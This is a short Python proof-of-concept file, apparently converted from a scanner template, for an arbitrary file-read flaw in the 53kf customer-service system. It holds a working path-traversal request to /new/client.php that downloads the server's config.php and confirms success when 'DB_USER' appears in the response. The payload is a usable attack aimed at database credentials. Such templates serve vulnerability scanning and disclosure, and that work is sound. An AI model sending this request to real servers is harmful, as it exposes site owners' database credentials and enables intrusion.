# -*- coding: utf-8 -*-
# POC: 53kf fileRead  [severity: medium]
# 源文件: 53kf-fileRead.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': '53kf-file-read',
 'info': {'name': '53kf fileRead',
          'author': 'Str1am',
          'severity': 'medium',
          'description': '漏洞存在于/new/Client/Lib/Action/DownloadAction.class.php\\n文件中，由于文件下载函数未限制文件类型及路径，导致攻击者可跨目录下载任意类型文件',
          'reference': 'http://wooyun.org/bugs/wooyun-2014-086882',
          'tags': '53kf,file_read'},
 'requests': [{'method': 'GET',
               'path': ['{{BaseURL}}/new/client.php?m=download&a=downloadFile&file=..%2F../new/Client/Conf/config.php'],
               'matchers-condition': 'and',
               'matchers': [{'type': 'status', 'status': [200]},
                            {'type': 'word',
                             'words': ['DB_USER'],
                             'part': 'body',
                             'condition': 'and'}]}]}
